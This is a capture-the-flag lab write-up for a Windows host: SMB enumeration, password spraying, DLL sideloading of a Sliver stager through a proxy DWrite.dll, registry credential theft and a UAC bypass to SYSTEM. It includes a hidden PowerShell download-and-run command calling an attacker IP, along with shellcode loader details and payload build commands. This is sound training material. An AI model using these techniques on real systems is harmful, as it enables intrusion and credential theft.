# Sideload Writeup

**Target:** 10.1.161.209 (EC2AMAZ-KQH42LS)
**Goal:** Obtain initial access and elevate to SYSTEM.

The target exposed SMB and RDP. Anonymous SMB access exposed the `IT` share and a penetration test report describing a weak password policy. Password spraying found valid credentials for `jade.moreno`, which had write access to `IT`. A proxy `DWrite.dll` was placed beside `RDCMan.exe` to sideload a Sliver stager. The resulting shell ran as `lewis.hopkins`. A Sliver UAC bypass extension then launched the same stager as SYSTEM.

## 1. Recon

Connected to the lab VPN using the provided profile and scanned the target. Only SMB and RDP were open.

    sudo openvpn --config challenge_lab_sidelo.ovpn
    nmap -Pn -p 80,443,445,3389,5985,5986 --open 10.1.161.209

![Nmap scan of the target](images/01-recon.png)

## 2. Anonymous SMB Access

The `IT` share was readable without credentials. It contained `RDCMan.exe`, `notes.txt`, `Eula.txt`, and `Penetration Test Results.pdf`.

    smbclient //10.1.161.209/IT -N -c 'recurse; ls'
    smbclient //10.1.161.209/IT -N -c 'get notes.txt; get Eula.txt'
    smbclient //10.1.161.209/IT -N -c 'get "Penetration Test Results.pdf"'
    pdftotext "Penetration Test Results.pdf" - | head -24

`notes.txt` mentioned remote access to Finance department computers. The penetration test report listed two useful findings:

- Weak Password Policy: no account lockout after brute-force attempts, and passwords were combinations of guessable words and years.
- Overly permissive file shares: the Guest account and employees could access sensitive documents.

`RDCMan.exe` was downloaded for offline analysis.

![Anonymous SMB enumeration and report findings](images/02-anon-smb.png)

## 3. Credential Discovery via Password Spraying

The weak password policy finding was used to build a targeted list of seasons, usernames, and years. NetExec then tried the list against the two usernames identified for the host.

    cat /tmp/sideload_pass.txt
    nxc smb 10.1.161.209 -u jade.moreno lewis.hopkins \
      -p /tmp/sideload_pass.txt --continue-on-success

The run produced some connection timeout errors, but returned a valid pair:

    EC2AMAZ-KQH42LS\jade.moreno:Winter2026

![Password spraying hit for jade.moreno](images/03-password-spray.png)

## 4. Authenticated SMB Access

Authenticated share enumeration confirmed that `jade.moreno` had read and write access to the `IT` share. A scheduled task runs `RDCMan.exe` from this directory every two minutes. Because `DWrite.dll` is loaded from the executable directory before `System32`, the writable share provides a DLL sideloading path.

    nxc smb 10.1.161.209 -u jade.moreno -p Winter2026 --shares
    smbclient //10.1.161.209/IT -U 'jade.moreno%Winter2026' -c 'ls'

![Authenticated SMB share permissions](images/04-auth-smb.png)

## 5. Payload Build

A proxy `DWrite.dll` was built with two actions:

- Export and forward `DWriteCreateFactory` to the real `C:\Windows\System32\DWrite.dll`.
- In `DllMain`, spawn PowerShell hidden to download `stager.exe` and run it from `C:\Windows\Temp`.

The proxy export uses the linker pragma:

    #pragma comment(linker,
      "/export:DWriteCreateFactory=C:\\Windows\\System32\\DWrite.DWriteCreateFactory,@1")

The payload thread starts the stager:

    powershell -WindowStyle Hidden -Command
      "Invoke-WebRequest http://10.200.150.240/stager.exe
       -OutFile C:\Windows\Temp\stager.exe;
       Start-Process C:\Windows\Temp\stager.exe"

The stager is a small WinINet executable. It downloads `shellc.bin`, allocates RWX memory with `VirtualAlloc`, reads the full response into it, and calls the buffer. Both files were compiled without a console window.

    x86_64-w64-mingw32-gcc -shared -o DWrite.dll DWrite.c -s
    x86_64-w64-mingw32-gcc -mwindows -o stager.exe stager.c -lwininet -s

![Proxy DLL and stager build](images/05-payload-build.png)

## 6. Shellcode and Hosting

Sliver generated amd64 Windows shellcode for an mTLS listener on `10.200.150.240:443`. A Python HTTP server on port 80 hosted both `stager.exe` and `shellc.bin`.

    sliver > generate --mtls 10.200.150.240:443 --os windows --arch amd64 \
             --format shellcode --shellcode-encoder none --save /tmp/shellc.bin
    sliver > mtls --lhost 10.200.150.240 --lport 443
    python3 -m http.server 80 --directory /tmp

![Sliver listener and HTTP server](images/06-listener-http.png)

## 7. Delivery and Trigger

Uploaded `DWrite.dll` to the `IT` share next to `RDCMan.exe`. On the next scheduled task run, the target requested `stager.exe` and then `shellc.bin`.

    smbclient //10.1.161.209/IT -U 'jade.moreno%Winter2026'
    smb: \> put /tmp/DWrite.dll DWrite.dll

![SMB upload and HTTP callbacks](images/07-delivery-trigger.png)

## 8. Initial Access as lewis.hopkins

The stager connected back to the mTLS listener and produced Sliver session `1beec400` as `lewis.hopkins`. The user flag was read from the user desktop.

    cat C:/Users/lewis.hopkins/Desktop/user.txt

User flag: `847bff66fe8d0575e49efd5d05ea****`

![Sliver session as lewis.hopkins and user flag](images/08-initial-shell.png)

## 9. Winlogon Autologon Credentials

The Winlogon autologon values were enumerated from the Sliver session. `DefaultUserName` was `lewis.hopkins` and `DefaultPassword` was stored as a readable string. The recovered password also authenticated over SMB and RDP.

    registry read --hive HKLM \
      "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\DefaultUserName"
    registry read --hive HKLM \
      "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\DefaultPassword"

Recovered password: `ZXJtYWhnZXJkYmx123`

![Winlogon autologon registry values](images/09-winlogon.png)

## 10. UAC Bypass Preparation

The session was a local administrator running at medium integrity. To execute a payload as SYSTEM, the `SspiUacBypass` BOF extension was used with the `coff-loader` dependency.

`stager.exe` was uploaded to `C:\IT\stager.exe` so it was reachable from the share, and `coff-loader` was installed through Armory.

    smbclient //10.1.161.209/IT -U 'jade.moreno%Winter2026' \
      -c 'put /tmp/stager.exe stager.exe'
    sliver > armory install coff-loader

![Uploading stager to IT and installing coff-loader](images/10-uac-setup.png)

## 11. UAC Bypass Execution

`SspiUacBypass` forged a network authentication token through SSPI datagram contexts, impersonated it, and used `CreateSvcRpc` to create a temporary service. The service executed `C:\IT\stager.exe` as SYSTEM.

    SspiUacBypass --file_to_execute "C:\IT\stager.exe"

![SspiUacBypass execution output](images/11-uac-execute.png)

## 12. SYSTEM Access and Root Flag

A second Sliver session, `b4b804bd`, connected from `C:\IT\stager.exe`. The token was `NT AUTHORITY\SYSTEM`, and the root flag was read from the Administrator desktop.

    whoami
    cat C:/Users/Administrator/Desktop/root.txt

Root flag: `714d5b3199aba579761d0f3c4d2b****`

![SYSTEM session and root flag](images/12-system-root.png)

## Flags

- User flag: `847bff66fe8d0575e49efd5d05ea****`
- Root flag: `714d5b3199aba579761d0f3c4d2b****`
